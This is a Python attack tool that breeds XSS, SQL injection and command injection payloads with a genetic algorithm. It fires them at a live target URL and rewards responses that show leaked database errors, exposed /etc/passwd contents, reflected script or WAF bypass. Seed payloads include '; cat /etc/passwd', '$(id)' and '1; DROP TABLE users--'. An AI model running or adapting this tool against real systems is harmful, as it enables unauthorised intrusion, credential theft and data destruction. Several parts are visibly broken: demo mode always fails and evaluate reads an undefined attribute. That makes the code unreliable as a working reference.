"""
BBRAH Genetic Payload Breeder
Pattern: DEAP (LGPL-3.0) + ge_api_tester (MIT) + GAXSS concepts.
Repos: https://github.com/DEAP/deap , https://github.com/copyleftdev/ge_api_tester 
Integrated from evolve_tester.py, grammar.py, utils.py

Sources:
  - ge_api_tester (copyleftdev) — DEAP Grammatical Evolution for API fuzzing
  - DEAP library — Distributed Evolutionary Algorithms in Python
  - GAXSS Academic Paper — Genetic Algorithm XSS Payload Generation
"""

import random
import copy
import time
import hashlib
import uuid
import requests
from dataclasses import dataclass, field
from typing import List, Dict, Any, Callable, Tuple, Optional
from enum import Enum

# ═══════════════════════════════════════════════════════════════
# 1. GENE REPRESENTATION — structured payload tokens
# ═══════════════════════════════════════════════════════════════

class PayloadGene(Enum):
    """Atomic building blocks for XSS/SQLi/Command Injection genes."""
    
    # === XSS Genes ===
    SCRIPT_TAG = "<script>"
    SCRIPT_CLOSE = "</script>"
    IMG_TAG = "<img "
    SVG_TAG = "<svg "
    DETAILS_TAG = "<details "
    MARQUEE_TAG = "<marquee "
    BODY_TAG = "<body "
    IFAME_TAG = "<iframe "
    OBJECT_TAG = "<object "
    EVENT_ONERROR = "onerror="
    EVENT_ONLOAD = "onload="
    EVENT_ONFOCUS = "onfocus="
    EVENT_ONMOUSEOVER = "onmouseover="
    EVENT_ONPOINTERENTER = "onpointerenter="
    EVENT_ONCLICK = "onclick="
    ALERT_PAYLOAD = "alert(1)"
    PROMPT_PAYLOAD = "prompt(1)"
    CONFIRM_PAYLOAD = "confirm()"
    CONSOLE_LOG = "console.log(1)"
    JS_PROTO = "javascript:"
    DATA_PROTO = "data:text/html,"
    SRC_ATTR = "src="
    HREF_ATTR = "href="
    ACTION_ATTR = "action="
    FORM_TAG = "<form>"
    INPUT_TAG = "<input>"
    
    # === SQLi Genes ===
    UNION_SELECT = "UNION SELECT"
    UNION_ALL = "UNION ALL"
    OR_TRUE = "OR 1=1"
    OR_TRUE_DASH = "OR 1=1--"
    AND_TRUE = "AND 1=1"
    AND_SLEEP = "AND SLEEP(5)"
    AND_BENCHMARK = "AND BENCHMARK(10000000,SHA1('test'))"
    WAITFOR_DELAY = "WAITFOR DELAY '0:0:5'"
    ORDER_BY = "ORDER BY"
    GROUP_BY = "GROUP BY"
    HAVING = "HAVING"
    COMMENT_DOUBLE = "--"
    COMMENT_HASH = "#"
    COMMENT_SLASH = "/*"
    COMMENT_CLOSE = "*/"
    QUOTE_SINGLE = "'"
    QUOTE_DOUBLE = '"'
    SEMICOLON = ";"
    EXECUTE = "EXEC"
    EXEC = "EXECUTE"
    XP_CMDSHELL = "xp_cmdshell"
    LOAD_FILE = "LOAD_FILE"
    INTO_OUTFILE = "INTO OUTFILE"
    INFORMATION_SCHEMA = "information_schema"
    SYSDATABASES = "sys.databases"
    
    # === Command Injection Genes ===
    CMD_CAT = "cat /etc/passwd"
    CMD_WHOAMI = "whoami"
    CMD_ID = "id"
    CMD_UNAME = "uname -a"
    CMD_LS = "ls -la"
    CMD_PWD = "pwd"
    CMD_HOSTNAME = "hostname"
    CMD_PS = "ps aux"
    CMD_NETSTAT = "netstat -an"
    CMD_IFCONFIG = "ifconfig"
    CMD_IP = "ip addr"
    CMD_ECHO = "echo"
    PIPE = "|"
    BACKTICK = "`"
    DOLLAR_PARENTHESES = "$("
    AMPERSAND = "&"
    DOUBLE_AMPERSAND = "&&"
    NEWLINE_CMD = "\n"
    CARRIAGE_RETURN = "\r"
    
    # === Encoding Modifiers ===
    URL_ENCODE_PERCENT = "%"
    HEX_ENCODE = "0x"
    DOUBLE_URL = "%25"
    CASE_RANDOM = "RANDOM_CASE"
    NULL_BYTE = "%00"
    UNICODE_ESCAPE = "\\u"
    HTML_ENTITY_AMP = "&"
    HTML_ENTITY_LT = "&lt;"
    HTML_ENTITY_GT = "&gt;"
    HTML_ENTITY_QUOT = "&quot;"
    HTML_ENTITY_APOS = "&#39;"
    PLUS_ENCODE = "+"
    TAB_ENCODE = "%09"
    NEWLINE_ENCODE = "%0A"
    
    # === Combinators & Whitespace ===
    SPACE = " "
    TAB = "\t"
    NEWLINE = "\n"
    CLOSE_TAG = ">"
    CLOSE_ANGLE = ">"
    OPEN_ANGLE = "<"
    EQUALS = "="
    COMMA = ","
    DOT = "."
    COLON = ":"
    BACKSLASH = "\\"
    SLASH = "/"
    QUESTION = "?"
    EXCLAMATION = "!"
    AT = "@"
    HASH = "#"
    DOLLAR = "$"
    CARET = "^"
    STAR = "*"
    UNDERSCORE = "_"
    DASH = "-"


# ═══════════════════════════════════════════════════════════════
# 2. FITNESS FUNCTION
# ═══════════════════════════════════════════════════════════════

@dataclass
class FitnessScore:
    """
    Multi-objective fitness — higher is better.
    Weights can be tuned per BBRAH configuration.
    """
    status_5xx: float = 0.0       # Server errors = high value (potential crash/injection)
    status_4xx_waf: float = 0.0   # WAF blocks = medium value (learning signal)
    status_200_success: float = 0.0  # Successful bypass
    reflection_quality: float = 0.0  # Payload appeared in response
    time_anomaly: float = 0.0     # Response time spike (blind SQLi/CMDi)
    content_length_anomaly: float = 0.0
    sql_error_leaked: float = 0.0
    xss_executed: float = 0.0
    cmd_executed: float = 0.0
    waf_bypass_score: float = 0.0
    
    @property
    def total(self) -> float:
        """Weighted sum — tunable weights per BBRAH config."""
        return (
            self.status_5xx * 2.0 +
            self.status_4xx_waf * 0.5 +
            self.status_200_success * 1.5 +
            self.reflection_quality * 3.0 +
            self.time_anomaly * 1.5 +
            self.content_length_anomaly * 1.0 +
            self.sql_error_leaked * 4.0 +
            self.xss_executed * 5.0 +
            self.cmd_executed * 5.0 +
            self.waf_bypass_score * 2.5
        )
    
    def to_dict(self) -> Dict[str, float]:
        """Convert to dictionary for JSON serialization."""
        return {
            "status_5xx": self.status_5xx,
            "status_4xx_waf": self.status_4xx_waf,
            "status_200_success": self.status_200_success,
            "reflection_quality": self.reflection_quality,
            "time_anomaly": self.time_anomaly,
            "content_length_anomaly": self.content_length_anomaly,
            "sql_error_leaked": self.sql_error_leaked,
            "xss_executed": self.xss_executed,
            "cmd_executed": self.cmd_executed,
            "waf_bypass_score": self.waf_bypass_score,
            "total": self.total
        }


# ═══════════════════════════════════════════════════════════════
# 3. GENETIC ENGINE
# ═══════════════════════════════════════════════════════════════

class GeneticPayloadBreeder:
    """
    GA-based payload evolution engine.
    
    Features:
    - Population: list of payload strings
    - Selection: tournament selection
    - Crossover: two-point crossover on tokenized genes
    - Mutation: single-gene replacement, encoding toggle, duplication, insertion
    - Elitism: top N% carry over unchanged
    - Hall of Fame: tracks best payloads across all generations
    
    Based on:
    - ge_api_tester evolve_tester.py (MIT)
    - DEAP library patterns (LGPL-3.0)
    - GAXSS academic research
    """

    def __init__(
        self,
        population_size: int = 50,
        generations: int = 20,
        mutation_rate: float = 0.15,
        crossover_rate: float = 0.7,
        elite_ratio: float = 0.1,
        fitness_fn: Optional[Callable[[str], FitnessScore]] = None,
        seed_payloads: Optional[List[str]] = None,
        gene_pool: Optional[List[PayloadGene]] = None,
        max_payload_length: int = 500,
        min_payload_length: int = 5,
    ):
        self.population_size = population_size
        self.generations = generations
        self.mutation_rate = mutation_rate
        self.crossover_rate = crossover_rate
        self.elite_count = max(1, int(population_size * elite_ratio))
        self.fitness_fn = fitness_fn
        if fitness_fn is None:
            raise ValueError("LiveFitnessProbe required for accurate results - no more heuristic scoring!")
        self.gene_pool = gene_pool or list(PayloadGene)
        self.max_payload_length = max_payload_length
        self.min_payload_length = min_payload_length
        
        # Initialize population from seeds or random
        if seed_payloads:
            self.population = list(seed_payloads)
            # Pad to population_size with random payloads
            while len(self.population) < population_size:
                self.population.append(self._random_payload())
        else:
            self.population = [self._random_payload() for _ in range(population_size)]
        
        self.hall_of_fame: List[Tuple[str, FitnessScore]] = []
        self.generation_history: List[Dict[str, Any]] = []
        self._generation = 0

    # ── Random payload generation ─────────────────────────
    def _random_payload(self, length: Optional[int] = None) -> str:
        """Generate a random payload from the gene pool."""
        if length is None:
            length = random.randint(self.min_payload_length, 20)
        
        genes = [random.choice(self.gene_pool).value for _ in range(length)]
        payload = "".join(genes)
        
        # Truncate if too long
        if len(payload) > self.max_payload_length:
            payload = payload[:self.max_payload_length]
        
        return payload

    def _tokenize(self, payload: str) -> List[str]:
        """Split payload into gene-sized chunks for crossover."""
        # Try to split on known gene boundaries
        chunk_size = max(2, len(payload) // 8)
        return [payload[i:i+chunk_size] for i in range(0, len(payload), chunk_size)]

    # ── Default fitness REMOVED - NO MORE HEURISTIC SCORING ────────────────────
    # _default_fitness method DELETED - must use LiveFitnessProbe for real HTTP verification

    # ── Selection: tournament ─────────────────────────────
    def _tournament_select(self, fitnesses: List[FitnessScore], k: int = 3) -> int:
        """Pick the best out of `k` random individuals."""
        candidates = random.sample(range(len(self.population)), min(k, len(self.population)))
        return max(candidates, key=lambda i: fitnesses[i].total)

    # ── Crossover: two-point ──────────────────────────────
    def _crossover(self, parent1: str, parent2: str) -> Tuple[str, str]:
        """Two-point crossover on tokenized payloads."""
        t1 = self._tokenize(parent1)
        t2 = self._tokenize(parent2)
        
        if len(t1) < 2 or len(t2) < 2:
            return parent1, parent2
        
        p1 = random.randint(1, len(t1) - 1)
        p2 = random.randint(1, len(t2) - 1)
        
        child1_parts = t1[:p1] + t2[p2:]
        child2_parts = t2[:p2] + t1[p1:]
        
        child1 = "".join(child1_parts)
        child2 = "".join(child2_parts)
        
        # Enforce length constraints
        child1 = child1[:self.max_payload_length]
        child2 = child2[:self.max_payload_length]
        
        return child1, child2

    # ── Mutation ──────────────────────────────────────────
    def _mutate(self, payload: str) -> str:
        """Apply one of several mutation strategies."""
        if not payload:
            return self._random_payload(length=5)
        
        strategy = random.choice([
            "replace", "insert", "delete", "encoding", 
            "duplicate", "swap", "truncate", "extend"
        ])
        
        chars = list(payload)
        idx = random.randint(0, len(chars) - 1) if chars else 0
        
        if strategy == "replace" and chars:
            chars[idx] = random.choice(self.gene_pool).value[0]
            
        elif strategy == "insert":
            insert_pos = random.randint(0, len(chars))
            gene_value = random.choice(self.gene_pool).value
            chars.insert(insert_pos, gene_value[0] if gene_value else "")
            
        elif strategy == "delete" and len(chars) > 1:
            chars.pop(idx)
            
        elif strategy == "encoding":
            # Wrap a segment in encoding
            gene = random.choice(self.gene_pool).value
            if gene and len(gene) > 0:
                chars.insert(idx, gene[0])
                
        elif strategy == "duplicate":
            start = max(0, idx - 3)
            end = min(len(chars), idx + 3)
            segment = "".join(chars[start:end])
            chars.insert(idx, segment)
            
        elif strategy == "swap" and len(chars) > 1:
            swap_idx = random.randint(0, len(chars) - 1)
            chars[idx], chars[swap_idx] = chars[swap_idx], chars[idx]
            
        elif strategy == "truncate" and len(chars) > 5:
            truncate_point = random.randint(1, len(chars) - 1)
            chars = chars[:truncate_point]
            
        elif strategy == "extend":
            extend_length = random.randint(1, 5)
            extension = "".join(random.choice(self.gene_pool).value[0] 
                               for _ in range(extend_length))
            chars.append(extension)
        
        result = "".join(chars)
        
        # Enforce constraints
        if len(result) > self.max_payload_length:
            result = result[:self.max_payload_length]
        if len(result) < self.min_payload_length:
            result = result + self._random_payload(self.min_payload_length - len(result))
            
        return result

    # ── Evolve one generation ─────────────────────────────
    def evolve_generation(self) -> List[FitnessScore]:
        """Run one generation: evaluate → select → crossover → mutate."""
        # 1. Evaluate fitness
        fitnesses = [self.fitness_fn(p) for p in self.population]
        
        # 2. Update Hall of Fame
        for p, f in zip(self.population, fitnesses):
            self.hall_of_fame.append((p, f))
        
        # Sort and keep top 50
        self.hall_of_fame.sort(key=lambda x: x[1].total, reverse=True)
        self.hall_of_fame = self.hall_of_fame[:50]
        
        # 3. Record generation stats
        best_fitness = max(f.total for f in fitnesses) if fitnesses else 0
        avg_fitness = sum(f.total for f in fitnesses) / len(fitnesses) if fitnesses else 0
        self.generation_history.append({
            "generation": self._generation,
            "best_fitness": best_fitness,
            "average_fitness": avg_fitness,
            "population_diversity": len(set(self.population)) / len(self.population)
        })
        
        # 4. Elitism - keep top performers unchanged
        sorted_indices = sorted(
            range(len(fitnesses)), 
            key=lambda i: fitnesses[i].total, 
            reverse=True
        )
        new_population = [self.population[i] for i in sorted_indices[:self.elite_count]]
        
        # 5. Breed rest of population
        while len(new_population) < self.population_size:
            p1_idx = self._tournament_select(fitnesses)
            p2_idx = self._tournament_select(fitnesses)
            
            child1 = self.population[p1_idx]
            child2 = self.population[p2_idx]
            
            # Crossover
            if random.random() < self.crossover_rate:
                child1, child2 = self._crossover(child1, child2)
            
            # Mutation
            if random.random() < self.mutation_rate:
                child1 = self._mutate(child1)
            if random.random() < self.mutation_rate and len(new_population) + 1 < self.population_size:
                child2 = self._mutate(child2)
            
            new_population.append(child1)
            if len(new_population) < self.population_size:
                new_population.append(child2)
        
        self.population = new_population
        self._generation += 1
        
        return fitnesses

    # ── Run full evolution ────────────────────────────────
    def run(self, verbose: bool = True) -> List[Tuple[str, FitnessScore]]:
        """Execute all generations and return top payloads."""
        for gen in range(self.generations):
            fitnesses = self.evolve_generation()
            best_idx = max(range(len(fitnesses)), key=lambda i: fitnesses[i].total)
            
            if verbose:
                best_payload = self.population[best_idx]
                display_payload = best_payload[:60] + "..." if len(best_payload) > 60 else best_payload
                print(f"Gen {gen+1:03d} | best={fitnesses[best_idx].total:.2f} | "
                      f"avg={sum(f.total for f in fitnesses)/len(fitnesses):.2f} | "
                      f"payload={display_payload}")
        
        return self.hall_of_fame[:10]

    def get_best_payload(self) -> Tuple[str, FitnessScore]:
        """Return the single best payload found so far."""
        if not self.hall_of_fame:
            # Run at least one generation if hall of fame is empty
            self.evolve_generation()
        return self.hall_of_fame[0] if self.hall_of_fame else ("", FitnessScore())

    def export_population(self, filepath: str):
        """Export current population to a text file."""
        with open(filepath, 'w') as f:
            for i, payload in enumerate(self.population):
                fitness = self.fitness_fn(payload)
                f.write(f"[{i}] fitness={fitness.total:.2f}\n")
                f.write(f"    {payload}\n\n")


# ═══════════════════════════════════════════════════════════════
# 4. LIVE-FITNESS PROBE (HTTP integration)
# ═══════════════════════════════════════════════════════════════

class LiveFitnessProbe:
    """
    Evaluate payload fitness against a live target.
    Sends HTTP requests and analyzes responses for injection success indicators.
    """

    SQL_ERROR_PATTERNS = [
        "sql", "mysql", "mariadb", "postgresql", "postgres", "sqlite",
        "oracle", "ora-", "msaccess", "odbc", "jdbc", "driver",
        "syntax error", "unclosed quotation", "quoted string not properly terminated",
        "missing operator", "boolean syntax", "invalid character",
        "warning.*mysql", "warning.*postgres", "warning.*sqlite",
        "database error", "db error", "query failed",
    ]
    
    CMD_EXECUTION_PATTERNS = [
        "root:", "bin:", "daemon:", "uid=", "gid=", "groups=",
        "linux", "darwin", "windows", "microsoft",
        "apache", "nginx", "iis", "httpd",
        "passwd", "shadow", "system32", "users",
    ]
    
    XSS_EXECUTION_PATTERNS = [
        "<script>", "alert(", "prompt(", "confirm(",
        "onerror=", "onload=", "onclick=", "onmouseover=",
        "console.log", "document.cookie", "window.location",
    ]

    def __init__(
        self, 
        url: str, 
        param: str, 
        method: str = "GET",
        baseline_mgr=None,  # NEW: BaselineManager from base_attack
        headers: Optional[Dict[str, str]] = None,
        cookies: Optional[Dict[str, str]] = None,
        timeout: int = 10,
        verify_ssl: bool = True,
    ):
        self.url = url
        self.param = param
        self.method = method.upper()
        self.baseline_mgr = baseline_mgr  # NEW
        self.headers = headers or {}
        self.cookies = cookies or {}
        self.timeout = timeout
        self.verify_ssl = verify_ssl
        self._request_count = 0
        self._baseline_established = False
        self._current_nonce = None
        self._baseline_times = []  # For z-score calculation

    def _establish_baseline(self) -> Tuple[float, int]:
        """Establish baseline response time and length."""
        try:
            start = time.monotonic()
            if self.method == "GET":
                resp = requests.get(
                    self.url, 
                    params={self.param: "NORMAL_VALUE"},
                    headers=self.headers,
                    cookies=self.cookies,
                    timeout=self.timeout,
                    verify=self.verify_ssl
                )
            else:
                resp = requests.post(
                    self.url,
                    data={self.param: "NORMAL_VALUE"},
                    headers=self.headers,
                    cookies=self.cookies,
                    timeout=self.timeout,
                    verify=self.verify_ssl
                )
            elapsed = time.monotonic() - start
            return elapsed, len(resp.text)
        except Exception:
            return 1.0, 5000  # Default baseline


    def _inject_nonce(self, payload: str) -> str:
        """Inject unique nonce into payload for verification."""
        nonce = uuid.uuid4().hex[:8]
        self._current_nonce = nonce
        # Wrap nonce in a way that doesn't break the payload
        if "<script>" in payload:
            return payload.replace("<script>", f"<script>/*{nonce}*/")
        if "UNION SELECT" in payload:
            return f"{payload} /*{nonce}*/"
        return f"{payload}{nonce}"

    def _check_zscore_anomaly(self, response_time: float) -> bool:
        """Check if response time is statistical outlier using z-score."""
        if len(self._baseline_times) < 3:
            return response_time > 4.0  # Fallback to absolute threshold
        
        import statistics
        mean = statistics.mean(self._baseline_times)
        stdev = statistics.stdev(self._baseline_times) if len(self._baseline_times) > 1 else 0
        
        if stdev == 0:
            return response_time > mean * 1.2
        
        zscore = (response_time - mean) / stdev
        return zscore > 3.0  # 3 standard deviations = outlier

    async def _ensure_baseline(self):
        """Establish baseline if not already done."""
        if not self._baseline_established and self.baseline_mgr:
            # Record baseline via BaselineManager
            baseline = await self.baseline_mgr.record_baseline(None, self.url)
            if baseline:
                self._baseline_times = [baseline.get("time", 1.0)] * 5
            self._baseline_established = True
    
    def evaluate(self, payload: str) -> FitnessScore:
        """Send payload to target and compute multi-objective fitness."""
        score = FitnessScore()
        self._request_count += 1
        
        # Inject nonce for verification
        payload_with_nonce = self._inject_nonce(payload)
        
        try:
            start = time.monotonic()
            
            if self.method == "GET":
                resp = requests.get(
                    self.url,
                    params={self.param: payload_with_nonce},
                    headers=self.headers,
                    cookies=self.cookies,
                    timeout=self.timeout,
                    verify=self.verify_ssl
                )
            else:
                resp = requests.post(
                    self.url,
                    data={self.param: payload},
                    headers=self.headers,
                    cookies=self.cookies,
                    timeout=self.timeout,
                    verify=self.verify_ssl
                )
            
            elapsed = time.monotonic() - start
            resp_lower = resp.text.lower()
            
            # === Status-based scoring ===
            if 500 <= resp.status_code < 600:
                score.status_5xx = 0.8 if resp.status_code != 503 else 0.5
            elif resp.status_code in (403, 406):
                score.status_4xx_waf = 0.6  # WAF block = learning signal
            elif resp.status_code == 429:
                score.status_4xx_waf = 0.4  # Rate limit hit
            elif resp.status_code == 200:
                score.status_200_success = 0.3  # Potential bypass
            
            # === Reflection quality (NONCE-BASED - NO FALSE POSITIVES) ===
            nonce = self._current_nonce
            if nonce and nonce in resp_lower:
                # Nonce reflected = our request came back = TRUE POSITIVE
                score.reflection_quality = 0.9
            elif payload.lower() in resp_lower:
                # Payload without nonce = lower confidence (might be cached)
                score.reflection_quality = 0.3
            
            # === Time anomaly (Z-SCORE based - ADAPTIVE THRESHOLDS) ===
            self._baseline_times.append(elapsed)
            if len(self._baseline_times) > 10:
                self._baseline_times.pop(0)
            
            if self._check_zscore_anomaly(elapsed):
                score.time_anomaly = 0.9  # Statistical outlier = strong signal
            
            # === SQL error leakage ===
            for pattern in self.SQL_ERROR_PATTERNS:
                if pattern in resp_lower:
                    score.sql_error_leaked = 0.7
                    break
            
            # === Command execution indicators ===
            for pattern in self.CMD_EXECUTION_PATTERNS:
                if pattern in resp_lower:
                    score.cmd_executed = 0.8
                    break
            
            # === XSS execution indicators ===
            for pattern in self.XSS_EXECUTION_PATTERNS:
                if pattern in resp_lower:
                    score.xss_executed = 0.8
                    break
            
            # === Content length anomaly ===
            if self.baseline_length > 0:
                length_diff = abs(len(resp.text) - self.baseline_length)
                score.content_length_anomaly = min(1.0, length_diff / 5000)
            else:
                score.content_length_anomaly = min(1.0, len(resp.text) / 20000)
            
            # === WAF bypass scoring ===
            # If we got a 200 OK with reflection, likely bypassed WAF
            if resp.status_code == 200 and score.reflection_quality > 0.5:
                score.waf_bypass_score = 0.8
            
        except requests.RequestException as e:
            # Network errors might indicate successful DoS or crash
            score.status_5xx = 0.3
        
        return score
    
    @property
    def request_count(self) -> int:
        """Total number of requests made."""
        return self._request_count


# ═══════════════════════════════════════════════════════════════
# 5. GRAMMAR-BASED PAYLOAD GENERATOR (Fenjing-inspired)
# ═══════════════════════════════════════════════════════════════

class GrammarBasedGenerator:
    """
    Generate payloads using context-free grammar rules.
    Inspired by Fenjing's SSTI payload generation approach.
    """
    
    # Grammar rules for different injection types
    GRAMMARS = {
        "xss": {
            "start": ["<script>{expr}</script>", "<img {attrs}>", "<svg {attrs}>"],
            "expr": ["alert(1)", "prompt(1)", "confirm()", "console.log(1)"],
            "attrs": ["src=x onerror={expr}", "onload={expr}", "onmouseover={expr}"],
        },
        "sqli": {
            "start": ["' {clause} --", "\" {clause} --", "{clause} #"],
            "clause": ["OR 1=1", "UNION SELECT {columns}", "AND SLEEP({num})"],
            "columns": ["NULL", "NULL,NULL", "1,2,3", "{table}"],
            "num": ["5", "10", "15"],
        },
        "cmdi": {
            "start": ["; {cmd}", "| {cmd}", "$( {cmd} )", "`{cmd}`"],
            "cmd": ["whoami", "id", "cat /etc/passwd", "ls -la", "uname -a"],
        },
    }
    
    def __init__(self, grammar_type: str = "xss"):
        self.grammar_type = grammar_type
        self.rules = self.GRAMMARS.get(grammar_type, self.GRAMMARS["xss"])
    
    def generate(self, depth: int = 2) -> str:
        """Generate a payload by expanding grammar rules."""
        return self._expand("start", depth)
    
    def _expand(self, rule: str, depth: int) -> str:
        """Recursively expand a grammar rule."""
        if depth <= 0 or rule not in self.rules:
            return rule
        
        options = self.rules[rule]
        chosen = random.choice(options)
        
        # Expand non-terminals in curly braces
        import re
        def replace(match):
            inner_rule = match.group(1)
            return self._expand(inner_rule, depth - 1)
        
        return re.sub(r'\{(\w+)\}', replace, chosen)


# ═══════════════════════════════════════════════════════════════
# DEMO & CLI INTERFACE
# ═══════════════════════════════════════════════════════════════

if __name__ == "__main__":
    import argparse
    
    parser = argparse.ArgumentParser(
        description="BBRAH Genetic Payload Breeder - Evolve attack payloads using GA"
    )
    parser.add_argument("--mode", choices=["demo", "live"], default="demo",
                       help="Run in demo mode or live HTTP testing")
    parser.add_argument("--target", type=str, help="Target URL for live mode")
    parser.add_argument("--param", type=str, default="q", help="Parameter name to test")
    parser.add_argument("--generations", type=int, default=15, help="Number of generations")
    parser.add_argument("--population", type=int, default=40, help="Population size")
    parser.add_argument("--mutation-rate", type=float, default=0.2, help="Mutation rate")
    parser.add_argument("--crossover-rate", type=float, default=0.7, help="Crossover rate")
    
    args = parser.parse_args()
    
    # Seed with known effective payloads
    seeds = [
        "<script>alert(1)</script>",
        "' UNION SELECT NULL--",
        "<img src=x onerror=alert(1)>",
        "' OR 1=1--",
        "javascript:alert(1)",
        "1' AND SLEEP(5)--",
        "; cat /etc/passwd",
        "| whoami",
        "$(id)",
        "<svg onload=alert(1)>",
        "' OR '1'='1",
        "1; DROP TABLE users--",
    ]
    
    print("=" * 70)
    print("BBRAH GENETIC PAYLOAD BREEDER")
    print("=" * 70)
    print(f"Mode: {args.mode}")
    print(f"Generations: {args.generations}")
    print(f"Population Size: {args.population}")
    print(f"Mutation Rate: {args.mutation_rate}")
    print(f"Crossover Rate: {args.crossover_rate}")
    print("=" * 70)
    
    if args.mode == "live" and args.target:
        print(f"\nTarget: {args.target}")
        print(f"Parameter: {args.param}")
        print("\nEstablishing baseline...")
        
        probe = LiveFitnessProbe(
            url=args.target,
            param=args.param,
            method="GET"
        )
        
        baseline_time, baseline_length = probe._establish_baseline()
        print(f"Baseline: time={baseline_time:.2f}s, length={baseline_length} bytes")
        
        breeder = GeneticPayloadBreeder(
            population_size=args.population,
            generations=args.generations,
            mutation_rate=args.mutation_rate,
            crossover_rate=args.crossover_rate,
            seed_payloads=seeds,
            fitness_fn=probe.evaluate,
        )
        
        print("\nStarting evolution...\n")
        top = breeder.run()
        
    else:
        # Demo mode with default fitness
        breeder = GeneticPayloadBreeder(
            population_size=args.population,
            generations=args.generations,
            mutation_rate=args.mutation_rate,
            crossover_rate=args.crossover_rate,
            seed_payloads=seeds,
        )
        
        print("\nStarting evolution (demo mode)...\n")
        top = breeder.run()
    
    # Display results
    print("\n" + "=" * 70)
    print("TOP 10 EVOLVED PAYLOADS")
    print("=" * 70)
    
    for i, (payload, fitness) in enumerate(top[:10]):
        display = payload[:70] + "..." if len(payload) > 70 else payload
        print(f"\n#{i+1:02d} | Fitness: {fitness.total:.2f}")
        print(f"     Payload: {display}")
        print(f"     Breakdown:")
        print(f"       - XSS Score: {fitness.xss_executed:.2f}")
        print(f"       - SQLi Score: {fitness.sql_error_leaked:.2f}")
        print(f"       - CMDi Score: {fitness.cmd_executed:.2f}")
        print(f"       - Reflection: {fitness.reflection_quality:.2f}")
        print(f"       - WAF Bypass: {fitness.waf_bypass_score:.2f}")
    
    print("\n" + "=" * 70)
    print("Generation Statistics:")
    for stat in breeder.generation_history[::max(1, len(breeder.generation_history)//5)]:
        print(f"  Gen {stat['generation']:03d}: Best={stat['best_fitness']:.2f}, "
              f"Avg={stat['average_fitness']:.2f}, Diversity={stat['population_diversity']:.2f}")
    
    print("\nEvolution complete!")
